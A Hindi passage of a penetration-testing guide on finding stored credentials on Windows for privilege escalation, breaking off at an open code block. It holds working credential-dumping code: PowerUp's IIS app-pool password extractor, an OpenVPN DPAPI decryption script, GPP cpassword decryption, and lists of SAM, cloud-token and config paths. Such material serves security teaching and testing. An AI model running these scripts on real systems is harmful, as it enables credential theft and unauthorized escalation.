लोग कभी-कभी स्टिकी नोट ऐप्लिकेशन में पासवर्ड और अन्य जानकारी सहेजते हैं। Microsoft का पैकेज्ड Sticky Notes ऐप आम तौर पर नोट्स को `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` पर संग्रहीत करता है; पुराने या अलग ऐप LevelDB सहित अन्य उपयोगकर्ता-प्रोफ़ाइल स्टोर का उपयोग कर सकते हैं। नोट्स न होने का निष्कर्ष निकालने के लिए SQLite फ़ाइल न मिलने को आधार मानने से पहले इंस्टॉल किए गए ऐप और स्टोरेज फ़ॉर्मैट की पहचान करें।

यदि Sticky Notes SQLite write-ahead logging का उपयोग कर रहा है, तो केवल `plum.sqlite` की कॉपी में हाल ही में कमिट किए गए नोट्स छूट सकते हैं। `plum.sqlite-wal` को डेटाबेस की एक सुसंगत कॉपी के साथ रखें, और उपलब्ध होने पर `plum.sqlite-shm` भी शामिल करें; साझा-मेमोरी इंडेक्स को फिर से बनाया जा सकता है, लेकिन WAL डेटाबेस की स्थायी स्थिति का हिस्सा है। [SQLite का WAL दस्तावेज़](https://www.sqlite.org/wal.html) देखें। किसी खाते का नाम या पासवर्ड रखने वाला नोट केवल एक संभावित क्रेडेंशियल का संकेत है: खाते, अनुमत पहुँच और पासवर्ड के पुनः उपयोग की अलग-अलग पुष्टि करें। एन्क्रिप्ट किए गए पासवर्ड-मैनेजर रिकॉर्ड के लिए उच्च विशेषाधिकार वाले लॉगिन की पुष्टि करने से पहले उसकी वास्तविक डिक्रिप्शन कुंजी और ऐप्लिकेशन-विशिष्ट व्याख्या भी आवश्यक है।

### AppCmd.exe

**ध्यान दें कि AppCmd.exe से पासवर्ड पुनर्प्राप्त करने के लिए आपको Administrator होना और High Integrity स्तर पर चलाना आवश्यक है।**\
**AppCmd.exe** , `%systemroot%\system32\inetsrv\` डायरेक्टरी में स्थित है।\
यदि यह फ़ाइल मौजूद है, तो संभव है कि कुछ **क्रेडेंशियल** कॉन्फ़िगर किए गए हों और उन्हें **पुनर्प्राप्त** किया जा सके।

यह कोड [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1) से निकाला गया था:

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

जाँचें कि `C:\Windows\CCM\SCClient.exe` मौजूद है।\
इंस्टॉलर **SYSTEM विशेषाधिकारों के साथ**चलाए जाते हैं, और उनमें से कई **DLL साइडलोडिंग के प्रति संवेदनशील हैं (जानकारी** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc) से)।

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>फ़ाइलें और रजिस्ट्री (क्रेडेंशियल)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>सहायता टूल की रजिस्ट्री में मौजूद क्रेडेंशियल-संबंधी आर्टिफ़ैक्ट

कुछ पुराने रिमोट-सपोर्ट इंस्टॉलेशन में निश्चित ऐप्लिकेशन रजिस्ट्री कुंजियों के अंतर्गत पासवर्ड-संबंधी मान-नाम मौजूद रहते हैं। उदाहरण के लिए, विक्रेता की [रजिस्ट्री-कुंजी संबंधी व्याख्या](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988) के अनुसार, TeamViewer का `SecurityPasswordAES` संस्करण 9 से पहले कॉन्फ़िगर किए गए स्थिर सत्र पासवर्ड की पहचान करता था। मान-नाम का संकेत केवल समीक्षा का सुराग है: उस क्रेडेंशियल का आकलन करने से पहले इंस्टॉल किए गए संस्करण, पढ़े जा सकने वाले मान-डेटा, फ़ॉर्मैट और मौजूदा प्रमाणीकरण व्यवहार की पुष्टि करें। रिमोट-सपोर्ट पासवर्ड से अधिक विशेषाधिकार वाले Windows खाते तक पहुँचने के लिए, उस खाते के लिए पासवर्ड का वास्तविक पुनः उपयोग और प्राधिकरण भी आवश्यक है। नियमित गणना के आउटपुट में सिफरटेक्स्ट और पुनर्प्राप्त पासवर्ड शामिल न करें।

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>सुरक्षित शीट वाली साझा स्प्रेडशीट

यदि संदेह हो कि पढ़ी जा सकने वाली साझा वर्कबुक में खाते का डेटा है, तो **फ़ाइल एन्क्रिप्शन** को वर्कशीट सुरक्षा या छिपे हुए कॉलम से अलग समझें। [Microsoft बताता है](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) कि वर्कशीट सुरक्षा संपादन को नियंत्रित करती है और यह सुरक्षा सुविधा नहीं है; इससे अपने-आप यह साबित नहीं होता कि वर्कबुक की सामग्री एन्क्रिप्ट की गई है। केवल अधिकृत और प्रासंगिक फ़ाइलों की समीक्षा करें और व्यापक गणना के दौरान संभावित गोपनीय जानकारी को प्रिंट करने से बचें। केवल पढ़ा जा सकने वाला `.xlsx` पथ, सुरक्षित शीट या छिपा हुआ कॉलम यह साबित नहीं करता कि क्रेडेंशियल मौजूद हैं या किसी खाते के पास अधिक विशेषाधिकार हैं; वास्तविक डेटा और मौजूदा खाते के अधिकारों की अलग-अलग पुष्टि करें।

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>CI सर्वर में सुरक्षित रखे गए बदलाव-पैच

बिल्ड पूरा होने के बाद भी CI सर्वर अपनी डेटा डायरेक्टरी में सबमिट किए गए सोर्स बदलाव रख सकता है। [TeamCity के दस्तावेज़](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) में `system/changes` को रिमोट-रन बदलावों के संग्रहण स्थान के रूप में बताया गया है; डेटा डायरेक्टरी कॉन्फ़िगर की जा सकती है और ज़रूरी नहीं कि वह `ProgramData` के अंतर्गत हो। पठनीय पैच किसी क्रेडेंशियल फ़ाइल, एन्क्रिप्शन कुंजी या दोनों का उपयोग करने वाली स्क्रिप्ट के हटाए गए या जोड़े गए संदर्भों को सुरक्षित रख सकता है। उदाहरण के लिए, PowerShell का `ConvertTo-SecureString -Key` वर्कफ़्लो AES कुंजी और एन्क्रिप्ट की गई स्ट्रिंग—दोनों की माँग करता है; [Microsoft के दस्तावेज़ बताते हैं](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) कि कुंजी अलग से दी जाती है। पहले केवल सुलभ पैच नामों की समीक्षा करें, फिर नियमित गणना आउटपुट में रहस्य प्रिंट किए बिना, प्राधिकरण के तहत प्रासंगिक सामग्री का निरीक्षण करें। केवल पैच पथ, एन्क्रिप्ट किया गया मान या कुंजी का संदर्भ किसी वैध क्रेडेंशियल या उच्च विशेषाधिकार वाली पहुँच को साबित नहीं करता। डेटा-डायरेक्टरी के ACL सीमित रखें और बिल्ड में बदलाव करते समय रहस्यों को कमिट करने से बचें।

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>कस्टम स्थानीय एडमिनिस्ट्रेटर पासवर्ड का रोटेशन

स्वनिर्मित पासवर्ड रोटेटर किसी स्थानीय सेवा में एन्क्रिप्ट किया हुआ स्थानीय एडमिनिस्ट्रेटर पासवर्ड रख सकता है, जबकि उसके डेटास्टोर क्रेडेंशियल किसी पठनीय `.env` फ़ाइल में या अपडेटर बाइनरी के पास रखे जाते हैं। अपडेटर के शेड्यूल्ड टास्क, खाते, कॉन्फ़िगरेशन ACL, लिसनर और डेटास्टोर अनुमतियों की एक साथ समीक्षा करें। केवल लूपबैक पर उपलब्ध डेटास्टोर तक भी वैध क्रेडेंशियल रखने वाला स्थानीय उपयोगकर्ता पहुँच सकता है, लेकिन केवल प्रमाणीकरण से यह साबित नहीं होता कि उसे संबंधित रिकॉर्ड पढ़ने की अनुमति है। यदि एन्क्रिप्शन सीड या कुंजी सामग्री सिफ़रटेक्स्ट के पास सुलभ है, तो एन्क्रिप्शन पर भरोसा करने से पहले सटीक कुंजी व्युत्पत्ति की समीक्षा करें। Go के [`math/rand`](https://pkg.go.dev/math/rand) का उपयोग करके उजागर सीड से नियतात्मक ढंग से AES कुंजी बनाने वाली योजना उस पासवर्ड की सुरक्षा के लिए अनुपयुक्त है; Go दस्तावेज़ बताते हैं कि यह पैकेज सुरक्षा-संवेदनशील यादृच्छिकता के लिए उपयुक्त नहीं है। किसी बरामद पासवर्ड को विशेषाधिकार-वृद्धि का मार्ग मानने से पहले पुष्टि करें कि वह वर्तमान है और स्थानीय Administrators समूह के खाते का है। केवल शेड्यूल्ड टास्क, `.env` पथ या एन्क्रिप्टेड ब्लॉब इनमें से किसी भी शर्त को साबित नहीं करता। नियमित गणना आउटपुट में पासवर्ड और कुंजी सामग्री शामिल न करें।

प्रबंधित स्थानीय एडमिनिस्ट्रेटर पासवर्ड के लिए [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) का उपयोग करें। इसकी डायरेक्टरी या Entra-समर्थित स्टोरेज और पहुँच नियंत्रण, कस्टम स्थानीय डेटास्टोर से अलग होते हैं; [Elasticsearch भूमिकाएँ](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) भी तय करती हैं कि प्रमाणीकृत डेटास्टोर उपयोगकर्ता किसी विशिष्ट इंडेक्स को पढ़ सकता है या नहीं।

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Java सर्वर प्लगइन आर्काइव और क्रेडेंशियल का पुनः उपयोग

कुछ Java सर्वर प्लगइन, सर्वर की `plugins` डायरेक्टरी में JAR आर्काइव के रूप में वितरित किए जाते हैं। पठनीय कस्टम प्लगइन में एम्बेड किया हुआ सेवा क्रेडेंशियल रखने वाला कॉन्फ़िगरेशन या बाइटकोड हो सकता है। आर्काइव की समीक्षा केवल प्राधिकरण मिलने पर करें और बरामद रहस्यों को नियमित गणना आउटपुट से बाहर रखें। केवल प्लगइन पथ से यह साबित नहीं होता कि कोई रहस्य मौजूद है, और बरामद सेवा पासवर्ड से उच्च विशेषाधिकार तभी मिलते हैं जब वह अधिक विशेषाधिकार वाले खाते के लिए भी मान्य हो। संबंधित फ़ाइल ACL जाँचें और पुनः उपयोग किए गए क्रेडेंशियल को अलग-अलग रहस्यों से बदलें। निर्देशिका संरचना के लिए [PaperMC की प्लगइन इंस्टॉलेशन गाइड](https://docs.papermc.io/paper/adding-plugins/) और आर्काइव की सामग्री के लिए [Oracle का JAR दस्तावेज़](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) देखें।

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Openfire एम्बेडेड डेटाबेस के क्रेडेंशियल

एम्बेडेड डेटाबेस का उपयोग करने वाला Openfire इंस्टॉलेशन `openfire.script` को `Openfire\embedded-db` के अंतर्गत रख सकता है। यदि मौजूदा खाते को इसे पढ़ने की अनुमति है, तो `OFUSER` रिकॉर्ड और `passwordKey` प्रॉपर्टी—दोनों की जाँच करें। Openfire का [उपयोगकर्ता-प्रदाता दस्तावेज़](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) बताता है कि पासवर्ड सादे टेक्स्ट में संग्रहीत किए जा सकते हैं या उस प्रॉपर्टी में रखी कुंजी से एन्क्रिप्ट किए जा सकते हैं। पुनर्प्राप्त पासवर्ड विशेषाधिकार-वृद्धि के लिए तभी मायने रखता है, जब वह अब भी अधिक विशेषाधिकार वाली पहचान के लिए मान्य हो; केवल फ़ाइल का नाम न तो पढ़ने की अनुमति सिद्ध करता है, न ही क्रेडेंशियल के दोबारा उपयोग को। पथ केवल इन्वेंटरी का संकेत है, इसलिए नियमित गणना के आउटपुट में डेटाबेस की सामग्री और क्रेडेंशियल शामिल न करें।

अलग `Openfire\conf\openfire.xml` फ़ाइल, बाहरी डेटाबेस के उपयोग के बावजूद, एडमिन कंसोल के कॉन्फ़िगर किए गए पोर्ट और बाइंड इंटरफ़ेस का पता दे सकती है। Openfire आम तौर पर अपने एडमिन कंसोल को लूपबैक पर बाइंड करता है; यदि लिसनर चल रहा हो, तो स्थानीय खाता फिर भी उस पते तक पहुँच सकता है। वास्तविक लिसनर, अधिकृत एडमिन भूमिका, प्लगइन अपलोड नीति और Openfire सेवा की पहचान—इन सभी की एक साथ जाँच करें। प्लगइन इंस्टॉल कर सकने वाला एडमिन प्लगइन कोड को सेवा के संदर्भ में चलवा सकता है; यदि सेवा LocalSystem के रूप में चलती है, तो उसे उच्च विशेषाधिकार प्राप्त हो सकते हैं। मिलता-जुलता खाता पासवर्ड या केवल पढ़ा जा सकने वाला कॉन्फ़िगरेशन पथ, एडमिन कंसोल तक पहुँच या कोड निष्पादन सिद्ध नहीं करता। विक्रेता की [इंस्टॉलेशन और प्लगइन प्रबंधन गाइड](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) देखें और [प्लगइन-अपलोड API प्रॉपर्टी](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html) देखें।

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>फॉरेंसिक प्रबंधन सर्वर कॉन्फ़िगरेशन

Velociraptor सर्वर कॉन्फ़िगरेशन, जिनका नाम आम तौर पर `server.config.yaml` होता है, उनमें आंतरिक CA की `CA.private_key` हो सकती है। यदि कम विशेषाधिकार वाला उपयोगकर्ता उस कुंजी को पढ़ सकता है, तो वह API क्लाइंट प्रमाणपत्र बना सकता है। इससे अधिक विशेषाधिकार मिलेंगे या नहीं, यह सर्वर की उपयोगकर्ता भूमिकाओं, API तक पहुँच और सर्वर या लक्षित एजेंट जिस पहचान के अंतर्गत चलता है, उस पर निर्भर करता है। क्लाइंट कॉन्फ़िगरेशन में अलग सामग्री होती है; केवल उसे पा लेने से सर्वर CA तक पहुँच सिद्ध नहीं होती। कुछ डिप्लॉयमेंट CA की निजी कुंजी ऑफ़लाइन रखते हैं, इसलिए पढ़े जा सकने वाले सर्वर कॉन्फ़िगरेशन में हस्ताक्षर करने वाली कुंजी मौजूद न भी हो सकती है।

Windows सर्वर पर, इंस्टॉलेशन निर्देशिका में **server** कॉन्फ़िगरेशन और किसी भी सुरक्षित बैकअप प्रति की ACL जाँचें। एक संभावित स्थान `%ProgramFiles%\VelociraptorServer\server.config.yaml` है; यदि सेवा का कॉन्फ़िगर किया गया पथ अलग हो, तो उसी का उपयोग करें। पुष्टि करें कि मौजूदा पहचान फ़ाइल पढ़ सकती है और `CA.private_key` वास्तव में मौजूद है। लॉग या गणना के आउटपुट में निजी कुंजी छापने से बचें। विक्रेता का `config api_client` वर्कफ़्लो क्लाइंट प्रमाणपत्र जारी करने के लिए CA कुंजी का उपयोग करता है, लेकिन सर्वर-साइड की प्रभावी भूमिका भी आवश्यक है; इसे बनाना या बदलना डेटास्टोर में लिखने की अनुमति या रीस्टार्ट की मांग कर सकता है। मौजूदा विशेषाधिकार-प्राप्त सर्वर पहचान, ऐसे लेखन उपलब्ध न होने पर भी, एक रास्ता दे सकती है। निष्पादन अधिकारों वाले API क्वेरी संबंधित सर्वर या एजेंट के संदर्भ में चलती हैं, जिन्हें अत्यधिक विशेषाधिकार प्राप्त हो सकते हैं।

सर्वर कॉन्फ़िगरेशन और बैकअप को कड़े ACL से सुरक्षित रखें, जहाँ संभव हो CA साइनिंग कुंजी को ऑफ़लाइन रखें, और API भूमिकाओं तथा लिसनर तक पहुँच सीमित करें। [Velociraptor API दस्तावेज़](https://docs.velociraptor.app/docs/server_automation/server_api/) और [सुरक्षा कॉन्फ़िगरेशन मार्गदर्शन](https://docs.velociraptor.app/docs/deployment/security/) देखें।

### <span class="translation-source-anchor" id="putty-creds"></span>Putty क्रेडेंशियल

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY एक अलग सेशन मैनेजर है। इसका मूल एन्क्रिप्टेड स्टोर `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat` पर हो सकता है, जबकि निर्यात किए गए सेशन बैकअप का नाम `sessions-backup.dat` हो सकता है और इसे कहीं और रखा जा सकता है। [SolarWinds की निर्यात मार्गदर्शिका](https://thwack.solarwinds.com/discussion/comment/115591) के अनुसार निर्यात पासवर्ड से एन्क्रिप्ट किए जाते हैं और उनमें सेशन, कुंजियाँ, स्क्रिप्ट, टैग तथा संबंध शामिल हो सकते हैं; इसका [सहायता फ़ोरम](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) मूल स्टोर की पहचान करता है। पहले फ़ाइल अनुमतियाँ और पथ जाँचें। इनमें से कोई फ़ाइल मिल जाने से उसका पासवर्ड पता नहीं चलता, न ही यह साबित होता है कि उसमें सहेजा गया कोई क्रेडेंशियल अब भी मान्य है या उसे उच्चतर विशेषाधिकार प्राप्त हैं।

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Putty SSH होस्ट कुंजियाँ

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>रजिस्ट्री में SSH कुंजियाँ

SSH निजी कुंजियाँ `HKCU\Software\OpenSSH\Agent\Keys` रजिस्ट्री कुंजी के भीतर रखी जा सकती हैं, इसलिए जाँचें कि उसमें कुछ दिलचस्प है या नहीं:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

यदि आपको उस पथ में कोई प्रविष्टि मिलती है, तो संभवतः वह सहेजी गई SSH कुंजी होगी। इसे एन्क्रिप्ट करके रखा जाता है, लेकिन [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract) का उपयोग करके आसानी से डिक्रिप्ट किया जा सकता है।\
इस तकनीक के बारे में अधिक जानकारी यहाँ है: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

यदि `ssh-agent` सेवा नहीं चल रही है और आप चाहते हैं कि वह बूट पर अपने आप शुरू हो, तो चलाएँ:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> ऐसा लगता है कि यह तकनीक अब मान्य नहीं है। मैंने कुछ SSH कुंजियाँ बनाई, उन्हें `ssh-add` से जोड़ा और SSH के ज़रिए एक मशीन में लॉगिन किया। रजिस्ट्री HKCU\Software\OpenSSH\Agent\Keys मौजूद नहीं है और procmon ने असममित कुंजी प्रमाणीकरण के दौरान `dpapi.dll` के उपयोग की पहचान नहीं की।

### <span class="translation-source-anchor" id="unattended-files"></span>अनअटेंडेड फ़ाइलें

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

आप इन फ़ाइलों को **metasploit** का उपयोग करके भी खोज सकते हैं: _post/windows/gather/enum_unattend_

उदाहरण सामग्री:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>SAM और SYSTEM बैकअप

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

पढ़ी जा सकने वाली Windows Imaging (`.wim`) बैकअप फ़ाइलों में ऑफ़लाइन `SAM`, `SECURITY` और `SYSTEM` हाइव भी हो सकते हैं। पहले स्थानीय रूप से उपलब्ध बैकअप या इमेज डायरेक्टरी देखें और कुछ भी निकालने से पहले इमेज के **सदस्य नाम** जाँचें; केवल `.wim` फ़ाइलनाम से यह साबित नहीं होता कि हाइव उजागर हैं, और सामान्य `install.wim`, `boot.wim` तथा रिकवरी इमेज अक्सर भटकाने वाले संकेत होते हैं। SMB शेयर एक अलग पहुँच मार्ग है और इसकी जाँच केवल तभी की जानी चाहिए जब वह शेयर दायरे में हो। Microsoft की [Windows इमेज संबंधी मार्गदर्शिका](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) और [रजिस्ट्री हाइव फ़ाइल संदर्भ](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives) देखें।

### <span class="translation-source-anchor" id="cloud-credentials"></span>क्लाउड क्रेडेंशियल

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### McAfee SiteList.xml

**SiteList.xml** नाम की फ़ाइल खोजें

### <span class="translation-source-anchor" id="cached-gpp-password"></span>कैश किया गया GPP पासवर्ड

पहले एक ऐसी सुविधा उपलब्ध थी, जिससे Group Policy Preferences (GPP) के माध्यम से मशीनों के समूह पर कस्टम स्थानीय एडमिनिस्ट्रेटर खाते तैनात किए जा सकते थे। हालाँकि, इस तरीके में गंभीर सुरक्षा खामियाँ थीं। पहला, SYSVOL में XML फ़ाइलों के रूप में संग्रहीत Group Policy Objects (GPOs) को डोमेन का कोई भी उपयोगकर्ता एक्सेस कर सकता था। दूसरा, इन GPPs में मौजूद पासवर्ड, जो सार्वजनिक रूप से दस्तावेज़ीकृत डिफ़ॉल्ट कुंजी का उपयोग करके AES256 से एन्क्रिप्ट किए गए थे, किसी भी प्रमाणित उपयोगकर्ता द्वारा डिक्रिप्ट किए जा सकते थे। इससे गंभीर जोखिम पैदा हुआ, क्योंकि इससे उपयोगकर्ताओं को उन्नत विशेषाधिकार मिल सकते थे।

इस जोखिम को कम करने के लिए, एक फ़ंक्शन विकसित किया गया जो स्थानीय रूप से कैश की गई ऐसी GPP फ़ाइलों को खोजता है जिनमें "cpassword" फ़ील्ड खाली नहीं होता। ऐसी फ़ाइल मिलने पर, फ़ंक्शन पासवर्ड को डिक्रिप्ट करके एक कस्टम PowerShell ऑब्जेक्ट लौटाता है। इस ऑब्जेक्ट में GPP और फ़ाइल के स्थान का विवरण शामिल होता है, जिससे इस सुरक्षा भेद्यता की पहचान और उसका निवारण करने में मदद मिलती है।

इन फ़ाइलों को `C:\ProgramData\Microsoft\Group Policy\history` में या _**C:\Documents और Settings\All Users\Application Data\Microsoft\Group Policy\history** (W Vista से पहले)_ में खोजें:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**cPassword डिक्रिप्ट करने के लिए:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

पासवर्ड प्राप्त करने के लिए crackmapexec का उपयोग करना:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>IIS वेब कॉन्फ़िगरेशन

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

क्रेडेंशियल वाले web.config का उदाहरण:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>IIS वेब रूट में बैकअप संग्रह

सेव किए जा रहे वेब रूट में सीधे रखी गई पुरानी ZIP बैकअप फ़ाइल से पिछली कॉन्फ़िगरेशन फ़ाइलें और फिर से इस्तेमाल किए जा सकने वाले क्रेडेंशियल उजागर हो सकते हैं। इसे उजागर जानकारी मानने से पहले साइट का कॉन्फ़िगर किया गया भौतिक पथ जाँचें और पता करें कि संग्रह वास्तव में HTTP के माध्यम से पहुँच योग्य है या नहीं। डिफ़ॉल्ट `C:\inetpub\wwwroot` पथ केवल एक संभावित स्थान है। स्थानीय फ़ाइलों की त्वरित सूची से संग्रह खोले बिना उनके नाम और आकार देखे जा सकते हैं:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

संग्रह के नाम से यह साबित नहीं होता कि उसमें कोई गुप्त जानकारी है या उससे मिला क्रेडेंशियल उच्चतर विशेषाधिकार देता है।

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN क्रेडेंशियल

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>लॉग

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>क्रेडेंशियल माँगें

यदि आपको लगता है कि उपयोगकर्ता उन्हें जानता हो सकता है, तो आप हमेशा **उपयोगकर्ता से उसके क्रेडेंशियल या किसी अन्य उपयोगकर्ता के क्रेडेंशियल दर्ज करने के लिए कह सकते हैं** (ध्यान दें कि क्लाइंट से सीधे **क्रेडेंशियल** **माँगना** वास्तव में **जोखिम भरा** है):

```bash
